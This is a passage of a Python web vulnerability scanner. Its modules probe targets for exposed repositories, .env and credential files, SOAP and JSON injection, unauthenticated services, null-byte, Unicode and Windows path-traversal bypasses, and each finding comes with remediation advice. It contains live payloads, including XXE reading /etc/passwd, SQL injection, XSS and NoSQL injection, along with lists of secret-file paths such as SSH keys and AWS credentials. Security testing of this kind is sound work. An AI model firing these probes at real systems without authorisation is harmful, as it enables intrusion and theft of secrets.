                if r.status_code == 200 and len(r.content) > 0:
                    content_preview = r.text[:300]
                    # Confirm it's a real VCS file
                    confirm_signs = {
                        "git": ["ref:","[core]","repositoryformatversion","HEAD","master","main"],
                        "svn": ["dir","10","12","svn:","wc-entries"],
                        "hg":  ["revlogv1","store","dotencode","fncache"],
                        "cvs": ["/cvsroot",":pserver:",":ext:"],
                        "bzr": ["Bazaar","Branch format"],
                    }
                    if any(s.lower() in content_preview.lower() for s in confirm_signs.get(vcs,[])):
                        add("git_svn_deep", {
                            "type": f"{vcs.upper()} Repository Exposed",
                            "severity": "Critical",
                            "url": ep,
                            "vcs": vcs,
                            "preview": content_preview[:200],
                            "detail": f"{vcs.upper()} repository file accessible at {ep} — full source code may be extractable",
                            "remediation": (
                                f"1. Block access to /.{vcs}/ in web server config\n"
                                f"2. Nginx: location ~ /\\.{vcs} {{ deny all; }}\n"
                                f"3. Apache: RedirectMatch 404 /\\.{vcs}\n"
                                f"4. Remove VCS directories from production servers\n"
                                f"5. Use .gitignore / deployment scripts that exclude VCS dirs"),
                        })
                        vuln(f"{vcs.upper()} Exposed: {ep}", "Critical")
                        found = True
                        # Try to extract more info from git
                        if vcs == "git":
                            for extra in ["/.git/config","/.git/logs/HEAD"]:
                                try:
                                    re2 = SESSION.get(base+extra, timeout=TIMEOUT, verify=False)
                                    if re2.status_code == 200 and re2.text.strip():
                                        info(f"  Git config/log accessible: {base+extra}")
                                        # Check for remote URLs with credentials
                                        if "@" in re2.text and "://" in re2.text:
                                            vuln(f"Git config contains URL with possible credentials!", "Critical")
                                            add("git_svn_deep", {
                                                "type": "Credentials in Git Config",
                                                "severity": "Critical",
                                                "url": base+extra,
                                                "detail": f"Git config may contain credentials in remote URL",
                                                "remediation": "Remove credentials from git remote URLs. Use SSH keys or credential managers.",
                                            })
                                except Exception:
                                    pass
            except Exception:
                pass
    if not found:
        good("Git/SVN Deep: No VCS repositories exposed")
    _module_done("git_svn_deep")


# ═══ MODULE 105 — ENV FILE EXPOSURE (v14.0) ════════════════════════
def env_file_exposure(url):
    """MODULE 105 — Environment file and secret config exposure."""
    if _module_skip("env_exposure"):
        info("Skipping ENV File Exposure (already done)"); return
    section("MODULE 105 — ENV FILE EXPOSURE","🔑")
    parsed = _up(url)
    base   = f"{parsed.scheme}://{parsed.netloc}"
    found  = False
    env_paths = [
        "/.env",".env.local",".env.production",".env.development",
        ".env.staging",".env.backup",".env.example",".env.sample",
        ".env.old",".env.bak",".env.orig",".env.save",".env.1",".env.2",
        "/config/.env","/.env.php","/.env.js","/app/.env","/src/.env",
        "/backend/.env","/api/.env","/server/.env","/web/.env",
        "/config/database.yml","/config/secrets.yml","/config/credentials.yml",
        "/config/application.yml","/config/config.yml","/config/settings.yml",
        "/.aws/credentials","/.aws/config",
        "/wp-config.php","/wp-config.php.bak","/wp-config.old",
        "/configuration.php","/config.php","/settings.php",
        "/database.php","/db.php","/db_config.php",
        "/composer.json","/composer.lock","/package.json","/yarn.lock",
        "/Dockerfile","/.dockerenv","/docker-compose.yml",
        "/Procfile","/app.yaml","/app.yml",
        "/.npmrc","/.yarnrc","/.pip.conf","/requirements.txt",
        "/Gemfile","/.bundle/config",
        "/.travis.yml","/.github/workflows/deploy.yml","/Jenkinsfile",
        "/.bash_history","/root/.bash_history","/.zsh_history",
        "/id_rsa","/id_rsa.pub","/.ssh/id_rsa","/.ssh/known_hosts",
        "/phpinfo.php","/info.php","/test.php","/debug.php",
        "/.htpasswd","/.htaccess","/web.config","/crossdomain.xml",
        "/robots.txt","/sitemap.xml","/humans.txt",
    ]
    # Signs that file contains secrets
    secret_signs = [
        "api_key","apikey","api key","secret","password","passwd","token",
        "access_key","secret_key","private_key","client_secret",
        "db_password","database_password","mysql_password","redis_password",
        "aws_access","aws_secret","s3_key","stripe_","twilio_",
        "sendgrid_","mailgun_","smtp_password","ftp_password",
        "ssh_key","rsa_key","begin rsa","begin openssh",
        "AKIA","sk_live_","pk_live_","ghp_","ghs_","xoxb-","xoxp-",
    ]
    for path in env_paths:
        if not path.startswith("/"):
            path = "/" + path
        ep = base + path
        try:
            r = SESSION.get(ep, timeout=TIMEOUT, verify=False)
            if r.status_code == 200 and len(r.content) > 10:
                content = r.text
                content_l = content.lower()
                # Find actual secrets
                found_secrets = [s for s in secret_signs if s in content_l]
                if found_secrets or path.endswith((".env",".yml",".yaml","config.php","wp-config.php")):
                    sev = "Critical" if found_secrets else "High"
                    # Extract potential key/value pairs
                    preview = content[:400].replace("<","&lt;")
                    add("env_exposure", {
                        "type": f"Sensitive File Exposed: {path}",
                        "severity": sev,
                        "url": ep,
                        "path": path,
                        "secrets_found": found_secrets[:5],
                        "preview": preview,
                        "detail": f"File '{path}' accessible ({len(content)} bytes). Contains secret indicators: {found_secrets[:5]}",
                        "remediation": (
                            f"1. Block {path} in web server config immediately\n"
                            "2. Rotate ALL exposed credentials/API keys\n"
                            "3. Move secrets to environment variables or vault\n"
                            "4. Add to .gitignore, never commit secrets\n"
                            "5. Use secret scanning in CI/CD (GitGuardian, truffleHog)"),
                    })
                    vuln(f"ENV/Secret file exposed: {ep} [secrets: {found_secrets[:3]}]", sev)
                    found = True
        except Exception:
            pass
    if not found:
        good("ENV Exposure: No environment files exposed")
    _module_done("env_exposure")


# ═══ MODULE 106 — SOURCE MAP EXPOSURE (v14.0) ══════════════════════
def source_map_exposure(url):
    """MODULE 106 — JavaScript source map exposure."""
    if _module_skip("source_map"):
        info("Skipping Source Map Exposure (already done)"); return
    section("MODULE 106 — SOURCE MAP EXPOSURE","🗺")
    parsed = _up(url)
    base   = f"{parsed.scheme}://{parsed.netloc}"
    found  = False
    # Find JS files from main page
    try:
        r = SESSION.get(url, timeout=TIMEOUT, verify=False)
        js_urls = re.findall(r'src=["\']([^"\']*\.js[^"\']*)["\']', r.text)
        js_urls = [j if j.startswith("http") else base+j for j in js_urls]
    except Exception:
        js_urls = []
    # Also check common JS paths
    common_js = ["/static/js/main.js","/assets/js/app.js","/js/app.js",
                 "/js/main.js","/dist/main.js","/bundle.js","/app.js"]
    all_js = list(set(js_urls[:10] + [base+p for p in common_js]))

    for js_url in all_js:
        # Check for sourceMappingURL comment in JS
        try:
            r = SESSION.get(js_url, timeout=TIMEOUT, verify=False)
            if r.status_code != 200: continue
            map_match = re.search(r'//[#@]\s*sourceMappingURL=(.+)', r.text)
            map_url = None
            if map_match:
                map_ref = map_match.group(1).strip()
                if map_ref.startswith("http"):
                    map_url = map_ref
                elif map_ref.startswith("data:"):
                    # Inline source map — still a finding
                    add("source_map", {
                        "type": "Inline Source Map",
                        "severity": "Medium",
                        "url": js_url,
                        "detail": f"Inline source map found in {js_url} — exposes original source code structure",
                        "remediation": "Remove //# sourceMappingURL directives from production JS files.",
                    })
                    vuln(f"Inline Source Map in {js_url}", "Medium")
                    found = True
                    continue
                else:
                    from urllib.parse import urljoin as _uj3
                    map_url = _uj3(js_url, map_ref)
            else:
                map_url = js_url + ".map"
            # Try to fetch .map file
            if map_url:
                mr = SESSION.get(map_url, timeout=TIMEOUT, verify=False)
                if mr.status_code == 200 and "sources" in mr.text:
                    try:
                        map_data = json.loads(mr.text)
                        sources = map_data.get("sources", [])
                        # Count source files
                        src_count = len(sources)
                        # Look for interesting files
                        interesting = [s for s in sources if any(
                            x in s.lower() for x in ["secret","config","key","auth","password","api"])]
                        add("source_map", {
                            "type": "JavaScript Source Map Exposed",
                            "severity": "High",
                            "url": map_url,
                            "js_file": js_url,
                            "source_count": src_count,
                            "interesting_sources": interesting[:5],
                            "detail": f"Source map at {map_url} exposes {src_count} original source files. Interesting: {interesting[:3]}",
                            "remediation": (
                                "1. Remove .map files from production deployment\n"
                                "2. Configure webpack to not generate source maps in prod\n"
                                "3. If needed, serve maps only internally (not publicly)\n"
                                "4. Set 'devtool: false' in webpack production config"),
                        })
                        vuln(f"Source Map exposed: {map_url} ({src_count} source files)", "High")
                        found = True
                    except Exception:
                        pass
        except Exception:
            pass
    if not found:
        good("Source Map: No exposed source maps found")
    _module_done("source_map")


# ═══ MODULE 107 — SOAP/WSDL INJECTION (v14.0) ═════════════════════
def soap_wsdl_scan(url):
    """MODULE 107 — SOAP/WSDL endpoint discovery and injection."""
    if _module_skip("soap_wsdl"):
        info("Skipping SOAP/WSDL Scan (already done)"); return
    section("MODULE 107 — SOAP/WSDL INJECTION","📡")
    parsed = _up(url)
    base   = f"{parsed.scheme}://{parsed.netloc}"
    found  = False
    wsdl_paths = [
        "/?wsdl","/?WSDL","/wsdl","/api/wsdl","/service?wsdl",
        "/services?wsdl","/ws?wsdl","/soap?wsdl","/rpc?wsdl",
        "/Service.asmx?wsdl","/WebService.asmx?wsdl","/api.asmx?wsdl",
        "/services/soap?wsdl","/services/api?wsdl","/v1/soap?wsdl",
        "/endpoint?wsdl","/xmlrpc","/xmlrpc.php","/rpc/",
        "/axis/services","/axis2/services","/jbossws/services",
    ]
    soap_injection_payloads = [
        # XXE via SOAP
        """<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/">
<soap:Body><test>&xxe;</test></soap:Body></soap:Envelope>""",
        # SQL injection via SOAP
        """<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/">
<soap:Body><search><term>' OR '1'='1</term></search></soap:Body></soap:Envelope>""",
        # XSS via SOAP
        """<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/">
<soap:Body><user><name><![CDATA[<script>alert(1)</script>]]></name></user></soap:Body></soap:Envelope>""",
    ]
    soap_headers = {"Content-Type": "text/xml; charset=utf-8",
                    "SOAPAction": '""'}
    # First find WSDL endpoints
    for path in wsdl_paths:
        ep = base + path
        try:
            r = SESSION.get(ep, timeout=TIMEOUT, verify=False)
            if r.status_code == 200:
                ct = r.headers.get("content-type","").lower()
                content_l = r.text.lower()
                if any(s in content_l for s in ["wsdl","soap","definitions","porttype","binding","service"]):
                    add("soap_wsdl", {
                        "type": "WSDL Endpoint Exposed",
                        "severity": "Medium",
                        "url": ep,
                        "detail": f"WSDL/SOAP endpoint exposed at {ep} — reveals API structure and operations",
                        "remediation": (
                            "1. Restrict WSDL access to authorized clients\n"
                            "2. Require authentication before WSDL exposure\n"
                            "3. Remove WSDL from public-facing endpoints\n"
                            "4. Implement WSS (Web Services Security) authentication"),
                    })
                    vuln(f"WSDL Exposed: {ep}", "Medium")
                    found = True
                    # Test SOAP injection on this endpoint
                    for payload in soap_injection_payloads:
                        try:
                            pr = SESSION.post(ep, data=payload.encode(),
                                              headers=soap_headers, timeout=TIMEOUT, verify=False)
                            resp_l = pr.text.lower()
                            if "root:" in resp_l or "etc/passwd" in resp_l:
                                add("soap_wsdl", {
                                    "type": "SOAP XXE Injection",
                                    "severity": "Critical",
                                    "url": ep,
                                    "detail": "SOAP endpoint vulnerable to XXE — /etc/passwd accessible via SOAP XXE",
                                    "remediation": "Disable XML external entity processing in SOAP parser.",
                                })
                                vuln(f"SOAP XXE at {ep}", "Critical")
                            elif "sql" in resp_l or "mysql" in resp_l or "ora-" in resp_l:
                                add("soap_wsdl", {
                                    "type": "SOAP SQL Injection",
                                    "severity": "High",
                                    "url": ep,
                                    "detail": "SOAP endpoint shows SQL error — may be vulnerable to injection",
                                    "remediation": "Use parameterized queries for all SOAP parameter handling.",
                                })
                                vuln(f"SOAP SQL Injection at {ep}", "High")
                        except Exception:
                            pass
        except Exception:
            pass
    if not found:
        good("SOAP/WSDL: No SOAP endpoints found")
    _module_done("soap_wsdl")


# ═══ MODULE 108-117 — EXPOSED SERVICES (v14.0) ════════════════════
def exposed_services_scan(url, target_ip=""):
    """MODULE 108-117 — Detect unauthenticated/exposed backend services."""
    if _module_skip("exposed_services"):
        info("Skipping Exposed Services (already done)"); return
    section("MODULE 108-117 — EXPOSED SERVICES (Redis·MongoDB·Elastic·Docker·K8s·Jenkins·SMTP·FTP·VNC·CouchDB)","🔌")
    parsed = _up(url)
    host   = parsed.netloc.split(":")[0]
    if not target_ip:
        try: target_ip = socket.gethostbyname(host)
        except Exception: target_ip = host
    found  = False

    services = [
        # (module_num, name, port, protocol, test_data, success_signs, severity)
        (108, "Redis",          6379, "tcp",  b"PING\r\n",           [b"+PONG",b"-ERR"],       "Critical"),
        (109, "MongoDB",        27017,"tcp",  b"\x41\x00\x00\x00",  [b"MongoDB",b"ismaster"], "Critical"),
        (110, "Elasticsearch",  9200, "http", None,                  ["cluster_name","nodes"], "Critical"),
        (111, "Docker API",     2375, "http", None,                  ["/containers","/images","Docker"], "Critical"),
        (112, "Kubernetes API", 8080, "http", None,                  ["apiVersion","kind","nodes"],       "Critical"),
        (113, "Kubernetes API", 6443, "https",None,                  ["apiVersion","kind"],    "Critical"),
        (114, "Jenkins",        8080, "http", None,                  ["jenkins","hudson","x-jenkins"],    "High"),
        (115, "CouchDB",        5984, "http", None,                  ["couchdb","version","db_name"],     "High"),
        (116, "Memcached",      11211,"tcp",  b"stats\r\n",          [b"STAT",b"uptime"],      "High"),
        (117, "RabbitMQ",       15672,"http", None,                  ["rabbitmq","vhost","queue"],        "High"),
    ]

    def _tcp_test(ip, port, data, signs, timeout=3):
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(timeout)
            s.connect((ip, port))
            if data: s.send(data)
            resp = s.recv(256)
            s.close()
            return any(sign in resp for sign in signs)
        except Exception:
            return False

    def _http_test(scheme, ip, port, path, signs, timeout=4):
        try:
            ep = f"{scheme}://{ip}:{port}{path}"
            r = SESSION.get(ep, timeout=timeout, verify=False)
            if r.status_code == 200:
                resp_l = r.text.lower()
                return any(s.lower() in resp_l for s in signs)
        except Exception:
            pass
        return False

    for mod_num, name, port, proto, test_data, signs, sev in services:
        vulnerable = False
        try:
            if proto == "tcp":
                vulnerable = _tcp_test(target_ip, port, test_data, signs)
            elif proto == "http":
                vulnerable = _http_test("http", target_ip, port, "/", signs)
            elif proto == "https":
                vulnerable = _http_test("https", target_ip, port, "/", signs)
            if vulnerable:
                add("exposed_services", {
                    "type": f"Exposed {name} (Module {mod_num})",
                    "severity": sev,
                    "url": f"{proto}://{target_ip}:{port}",
                    "service": name,
                    "port": port,
                    "detail": f"{name} service on port {port} is accessible without authentication — data at risk",
                    "remediation": (
                        f"1. Bind {name} to localhost: bind 127.0.0.1\n"
                        f"2. Enable {name} authentication\n"
                        f"3. Use firewall to block port {port} from internet\n"
                        f"4. Place {name} behind VPN or private network"),
                })
                vuln(f"Exposed {name} on {target_ip}:{port} — UNAUTHENTICATED", sev)
                found = True
        except Exception:
            pass

    # SMTP Open Relay test
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.settimeout(5)
        if s.connect_ex((target_ip, 25)) == 0:
            s.recv(512)
            s.send(b"EHLO test.com\r\n"); s.recv(512)
            s.send(b"MAIL FROM:<test@test.com>\r\n")
            resp = s.recv(512)
            s.send(b"RCPT TO:<victim@external.com>\r\n")
            resp2 = s.recv(512)
            s.send(b"QUIT\r\n")
            s.close()
            if b"250" in resp2:
                add("exposed_services", {
                    "type": "SMTP Open Relay (Module 118)",
                    "severity": "High",
                    "url": f"smtp://{target_ip}:25",
                    "detail": f"SMTP on port 25 accepts relay to external domains — can be abused for spam/phishing",
                    "remediation": "Configure SMTP to relay only for authenticated users. Set mynetworks properly in Postfix.",
                })
                vuln(f"SMTP Open Relay at {target_ip}:25", "High")
                found = True
    except Exception:
        pass

    # Anonymous FTP test
    try:
        import ftplib as _ftp
        ftp = _ftp.FTP()
        ftp.connect(target_ip, 21, timeout=5)
        resp = ftp.login("anonymous", "webscan@test.com")
        files = ftp.nlst()
        ftp.quit()
        add("exposed_services", {
            "type": "Anonymous FTP Access (Module 119)",
            "severity": "High",
            "url": f"ftp://{target_ip}:21",
            "files": files[:10],
            "detail": f"FTP anonymous login allowed — {len(files)} files/dirs visible: {files[:5]}",
            "remediation": "Disable anonymous FTP access. Require authentication for all FTP access.",
        })
        vuln(f"Anonymous FTP at {target_ip}:21 ({len(files)} files visible)", "High")
        found = True
    except Exception:
        pass

    if not found:
        good("Exposed Services: No unauthenticated services detected")
    _module_done("exposed_services")


# ═══ MODULE 118 — CSP ANALYSIS (v14.0) ════════════════════════════
def csp_analysis_scan(url):
    """MODULE 118 — Content Security Policy analysis and bypass detection."""
    if _module_skip("csp_analysis"):
        info("Skipping CSP Analysis (already done)"); return
    section("MODULE 118 — CSP ANALYSIS","🛡")
    found = False
    try:
        r = SESSION.get(url, timeout=TIMEOUT, verify=False)
        csp = (r.headers.get("Content-Security-Policy","") or
               r.headers.get("Content-Security-Policy-Report-Only",""))
        if not csp:
            add("csp_analysis", {
                "type": "Missing Content-Security-Policy",
                "severity": "Medium",
                "url": url,
                "detail": "No Content-Security-Policy header — XSS attacks have no browser-level mitigation",
                "remediation": "Implement a strict CSP: default-src 'self'; script-src 'self'; object-src 'none';",
            })
            vuln("Missing CSP header", "Medium")
            found = True
        else:
            info(f"CSP found: {csp[:100]}...")
            issues = []
            # Unsafe directives
            if "'unsafe-inline'" in csp:
                issues.append(("'unsafe-inline' in CSP — allows inline scripts (XSS risk)", "High"))
            if "'unsafe-eval'" in csp:
                issues.append(("'unsafe-eval' in CSP — allows eval() (XSS risk)", "High"))
            if "data:" in csp and "script-src" in csp:
                issues.append(("data: URI in script-src — allows XSS via data URIs", "High"))
            if "http://" in csp:
                issues.append(("HTTP (non-HTTPS) source in CSP — allows MITM bypass", "Medium"))
            # Wildcard sources
            if "script-src *" in csp or "script-src: *" in csp:
                issues.append(("Wildcard * in script-src — CSP provides no protection", "High"))
            if "default-src *" in csp:
                issues.append(("Wildcard * in default-src — CSP bypassed entirely", "High"))
            # Missing directives
            if "default-src" not in csp and "script-src" not in csp:
                issues.append(("No default-src or script-src — scripts can load from anywhere", "Medium"))
            if "object-src" not in csp and "default-src" not in csp:
                issues.append(("Missing object-src — Flash/plugin-based XSS possible", "Low"))
            if "frame-ancestors" not in csp and "X-Frame-Options" not in r.headers:
                issues.append(("No frame-ancestors in CSP and no X-Frame-Options — clickjacking risk", "Medium"))
            for issue, sev in issues:
                add("csp_analysis", {
                    "type": f"CSP Weakness: {issue[:60]}",
                    "severity": sev,
                    "url": url,
                    "csp": csp[:300],
                    "detail": issue,
                    "remediation": "Tighten CSP: remove 'unsafe-inline', 'unsafe-eval', wildcards. Use nonces or hashes for inline scripts.",
                })
                vuln(f"CSP Issue: {issue[:80]}", sev)
                found = True
    except Exception as _e:
        warn(f"CSP Analysis error: {_e}")
    if not found:
        good("CSP Analysis: CSP header present and no major weaknesses found")
    _module_done("csp_analysis")


# ═══ MODULE 119 — NULL BYTE INJECTION (v14.0) ══════════════════════
def null_byte_injection_scan(url):
    """MODULE 119 — Null byte injection for filter bypass."""
    if _module_skip("null_byte"):
        info("Skipping Null Byte Injection (already done)"); return
    section("MODULE 119 — NULL BYTE INJECTION","⬛")
    parsed = _up(url)
    base   = f"{parsed.scheme}://{parsed.netloc}"
    params = parse_qs(parsed.query)
    found  = False
    payloads = [
        ("%00", "URL-encoded null byte"),
        ("%00.jpg", "Null byte extension bypass"),
        ("test%00.php", "PHP file access bypass"),
        ("%00/etc/passwd", "Null byte path traversal"),
        ("test%00<script>", "Null byte XSS bypass"),
        ("../../../../etc/passwd%00", "Traversal + null terminator"),
        ("%00%00%00", "Multiple null bytes"),
    ]
    success_signs = ["root:","[php","fatal error","warning:","include(",
                     "file not found","no such file","permission denied"]
    test_params = list(params.keys())[:3] if params else ["file","page","include","path","name"]
    for pname in test_params:
        for payload, desc in payloads:
            ep = f"{base}{parsed.path}?{pname}={payload}"
            try:
                r = SESSION.get(ep, timeout=TIMEOUT, verify=False)
                resp_l = r.text.lower()
                if any(s in resp_l for s in success_signs):
                    add("null_byte", {
                        "type": "Null Byte Injection",
                        "severity": "High",
                        "url": ep,
                        "param": pname,
                        "payload": payload,
                        "detail": f"Null byte injection '{payload}' on param '{pname}' — {desc} — may bypass file extension filters",
                        "remediation": (
                            "1. Validate and sanitize all user input\n"
                            "2. Use language-native functions for file operations\n"
                            "3. Remove null bytes from input before processing\n"
                            "4. Modern PHP (5.3+) blocks null bytes in file functions"),
                    })
                    vuln(f"Null Byte Injection [{pname}={payload}]", "High")
                    found = True
            except Exception:
                pass
    if not found:
        good("Null Byte: No null byte injection found")
    _module_done("null_byte")


# ═══ MODULE 120 — BUSINESS LOGIC FLAWS (v14.0) ════════════════════
def json_injection_scan(url):
    """MODULE 121 — JSON injection and parameter pollution."""
    if _module_skip("json_inject"):
        info("Skipping JSON Injection (already done)"); return
    section("MODULE 121 — JSON INJECTION","{ }")
    parsed = _up(url)
    base   = f"{parsed.scheme}://{parsed.netloc}"
    found  = False
    payloads = [
        '{"role":"admin"}',
        '{"admin":true,"user":"test"}',
        '{"__proto__":{"admin":true}}',
        '{"constructor":{"prototype":{"admin":true}}}',
        '{"$where":"1==1"}',
        '{"$gt":""}',
        '{"username":"admin","password":{"$gt":""}}',
        '{"id":{"$regex":".*"}}',
        '{"key":"value","extra_field":"injected"}',
        '{"user_id":1,"admin":true}',
    ]
    api_paths = ["/api","/api/v1","/api/v2","/api/users","/api/login",
                 "/api/auth","/api/data","/json","/graphql"]
    hdrs = {"Content-Type":"application/json","Accept":"application/json"}
    error_signs = ["error","exception","traceback","undefined","syntax","invalid json",
                   "unexpected token","json parse","jsonexception"]
    success_signs = ["admin","true","role","token","access","granted","success"]
    for path in api_paths:
        ep = base + path
        try:
            r0 = SESSION.get(ep, timeout=TIMEOUT, verify=False)
            if r0.status_code not in (200, 201, 400, 405): continue
            for payload in payloads:
                try:
                    r = SESSION.post(ep, data=payload.encode(),
                                     headers=hdrs, timeout=TIMEOUT, verify=False)
                    resp_l = r.text.lower()
                    if r.status_code in (200,201) and any(s in resp_l for s in success_signs):
                        add("json_inject", {
                            "type": "JSON Injection",
                            "severity": "High",
                            "url": ep,
                            "payload": payload,
                            "detail": f"JSON injection payload '{payload[:60]}' produced success response at {ep}",
                            "remediation": (
                                "1. Validate JSON schema strictly\n"
                                "2. Never use eval() on JSON input\n"
                                "3. Whitelist expected JSON fields\n"
                                "4. Use JSON schema validation libraries"),
                        })
                        vuln(f"JSON Injection at {ep}", "High")
                        found = True
                        break
                    elif any(s in resp_l for s in error_signs):
                        add("json_inject", {
                            "type": "JSON Error Disclosure",
                            "severity": "Low",
                            "url": ep,
                            "payload": payload,
                            "detail": f"JSON parsing error exposed with payload at {ep}",
                            "remediation": "Return generic error messages. Do not expose JSON parser errors.",
                        })
                except Exception:
                    pass
        except Exception:
            pass
    if not found:
        good("JSON Injection: No injection points found")
    _module_done("json_inject")


# ═══ MODULE 122 — API VERSIONING ATTACK (v14.0) ════════════════════
def api_version_attack(url):
    """MODULE 122 — Test old/unpatched API versions."""
    if _module_skip("api_version"):
        info("Skipping API Version Attack (already done)"); return
    section("MODULE 122 — API VERSION ATTACK","📡")
    parsed = _up(url)
    base   = f"{parsed.scheme}://{parsed.netloc}"
    found  = False
    # Common API version patterns
    version_paths = [
        "/v1","/v2","/v3","/v4","/v0",
        "/api/v1","/api/v2","/api/v3","/api/v4","/api/v0",
        "/api/v1.0","/api/v2.0","/api/v1.1",
        "/api/2019-01-01","/api/2020-01-01","/api/2018-01-01",
        "/api/beta","/api/alpha","/api/dev","/api/test",
        "/api/legacy","/api/old","/api/deprecated",
        "/v1/admin","/v1/users","/v1/data","/v2/admin",
        "/api/v1/admin","/api/v1/users","/api/v1/config",
    ]
    # Common endpoints to test per version
    test_endpoints = ["/users","/admin","/config","/settings","/data",""]
    sensitive_patterns = ["admin","token","secret","password","key","config","debug","internal"]
    detected_versions = []
    for ver_path in version_paths:
        try:
            r = SESSION.get(base+ver_path, timeout=TIMEOUT, verify=False)
            if r.status_code in (200, 401, 403):
                detected_versions.append(ver_path)
                # Check if old version has less auth
                if r.status_code == 200:
                    resp_l = r.text.lower()
                    if any(s in resp_l for s in sensitive_patterns):
                        sev = "High" if "admin" in resp_l or "token" in resp_l else "Medium"
                        add("api_version", {
                            "type": f"Old API Version Accessible: {ver_path}",
                            "severity": sev,
                            "url": base+ver_path,
                            "detail": f"API version {ver_path} accessible and returns sensitive data — may be unpatched",
                            "remediation": (
                                "1. Decommission or restrict old API versions\n"
                                "2. Apply same security patches to all API versions\n"
                                "3. Redirect old versions to current with 301\n"
                                "4. Require authentication on all API versions"),
                        })
                        vuln(f"Old API version accessible: {base+ver_path}", sev)
                        found = True
        except Exception:
            pass
    # Compare versions — if v1 returns more data than v3, that's a finding
    if len(detected_versions) > 1:
        info(f"API Version: found {len(detected_versions)} versions: {detected_versions[:5]}")
    if not found and detected_versions:
        good(f"API Version: {len(detected_versions)} versions found but no security issues detected")
    elif not found:
        good("API Version: No old API versions accessible")
    _module_done("api_version")


# ═══ MODULE 123 — UNICODE NORMALIZATION ATTACK (v14.0) ═════════════
def unicode_normalization_scan(url):
    """MODULE 123 — Unicode normalization and homograph attacks."""
    if _module_skip("unicode_norm"):
        info("Skipping Unicode Normalization (already done)"); return
    section("MODULE 123 — UNICODE NORMALIZATION","🌐")
    parsed = _up(url)
    base   = f"{parsed.scheme}://{parsed.netloc}"
    found  = False
    # Unicode normalization bypass payloads
    payloads = [
        # Overlong UTF-8 sequences
        ("%c0%af",          "Overlong slash — path traversal bypass"),
        ("%c1%9c",          "Overlong backslash"),
        ("%e0%80%af",       "3-byte overlong slash"),
        # Unicode path traversal
        ("%2e%2e%c0%af",    "Unicode ../ bypass"),
        ("..%c0%af",        "Mixed unicode traversal"),
        # Homograph payloads in params
        ("\u0041\u0064\u006d\u0069\u006e", "Unicode admin"),  # Admin in Unicode
        ("%u002e%u002e%u002f", "Unicode escaped ../"),
        # Case normalization
        ("ADMIN","Uppercase admin bypass"),
        ("Admin","Mixed case bypass"),
        # Zero-width characters
        ("ad\u200bmin","Zero-width space in admin"),
        ("ad\ufeffmin","BOM injection"),
    ]
    path_params = list(parse_qs(parsed.query).keys())[:2] or ["path","file","user","role","page"]
    admin_paths = ["/admin","/Admin","/ADMIN",
                   "/\u0061\u0064\u006d\u0069\u006e",   # Unicode admin
                   "/%61%64%6d%69%6e",                   # Hex encoded
                   "/%2561%2564%256d%2569%256e",          # Double encoded
                   ]
    # Test path-based unicode bypass
    for path in admin_paths:
        try:
            r = SESSION.get(base+path, timeout=TIMEOUT, verify=False)
            if r.status_code in (200,):
                resp_l = r.text.lower()
                if any(s in resp_l for s in ["admin","dashboard","control","panel"]):
                    add("unicode_norm", {
                        "type": "Unicode Path Bypass",
                        "severity": "High",
                        "url": base+path,
                        "detail": f"Admin path accessible via unicode encoding: {base+path}",
                        "remediation": (
                            "1. Normalize all URLs before access control checks\n"
                            "2. Decode percent-encoding before path comparison\n"
                            "3. Use framework-level normalization\n"
                            "4. Test access controls with encoded paths"),
                    })
                    vuln(f"Unicode Path Bypass: {base+path}", "High")
                    found = True
        except Exception:
            pass
    # Test parameter-based unicode
    for pname in path_params:
        for payload, desc in payloads[:5]:
            ep = f"{base}{parsed.path}?{pname}={payload}"
            try:
                r = SESSION.get(ep, timeout=TIMEOUT, verify=False)
                if r.status_code == 200 and len(r.content) > 0:
                    resp_l = r.text.lower()
                    if "root:" in resp_l or "admin" in resp_l:
                        add("unicode_norm", {
                            "type": "Unicode Parameter Bypass",
                            "severity": "High",
                            "url": ep,
                            "payload": payload,
                            "detail": f"Unicode bypass '{desc}' succeeded on param '{pname}'",
                            "remediation": "Normalize unicode input before validation. Use NFC normalization.",
                        })
                        vuln(f"Unicode bypass [{pname}={payload}]: {desc}", "High")
                        found = True
            except Exception:
                pass
    if not found:
        good("Unicode Normalization: No bypass found")
    _module_done("unicode_norm")


# ═══ MODULE 124 — WINDOWS PATH TRAVERSAL (v14.0) ══════════════════
def windows_path_traversal_scan(url):
    """MODULE 124 — Windows-specific path traversal attacks."""
    if _module_skip("win_traversal"):
        info("Skipping Windows Path Traversal (already done)"); return
    section("MODULE 124 — WINDOWS PATH TRAVERSAL","🪟")
    parsed = _up(url)
    base   = f"{parsed.scheme}://{parsed.netloc}"
    params = parse_qs(parsed.query)
    found  = False
    win_payloads = [
        ("..\\..\\..\\windows\\win.ini",       "Classic Windows traversal"),
        ("..%5c..%5c..%5cwindows%5cwin.ini",   "URL-encoded backslash"),
        ("..\\..\\.\\windows\\system32\\drivers\\etc\\hosts", "Windows hosts file"),
        ("..%5c..%5cwindows%5csystem32%5cdrivers%5cetc%5chosts","Encoded hosts"),
        ("C:\\windows\\win.ini",               "Absolute Windows path"),
        ("C:/windows/win.ini",                 "Forward slash Windows path"),
        ("%2e%2e%5c%2e%2e%5cwindows%5cwin.ini","Double encoded"),
        ("....\\\\....\\\\windows\\win.ini",   "Double dot bypass"),
        ("/../../windows/win.ini",             "Linux-style but Windows target"),
        ("C:\\\\windows\\\\win.ini",           "Double backslash"),
        ("%c0%5c..%c0%5cwindows%c0%5cwin.ini", "Unicode + backslash"),
    ]
    win_success_signs = ["[fonts]","[extensions]","[mci extensions]","[files]",
                         "[mail]","windows","ini","[boot loader]","localhost"]
    test_params = list(params.keys())[:3] if params else ["file","path","page","include","load","doc"]
    for pname in test_params:
        for payload, desc in win_payloads:
            ep = f"{base}{parsed.path}?{pname}={_ue(payload)}"
            try:
                r = SESSION.get(ep, timeout=TIMEOUT, verify=False)
                resp_l = r.text.lower()
                if any(s in resp_l for s in win_success_signs):
                    add("win_traversal", {
                        "type": "Windows Path Traversal",
                        "severity": "Critical",
                        "url": ep,
                        "param": pname,
                        "payload": payload,
                        "detail": f"Windows file accessible via traversal '{desc}' on param '{pname}'",
                        "remediation": (
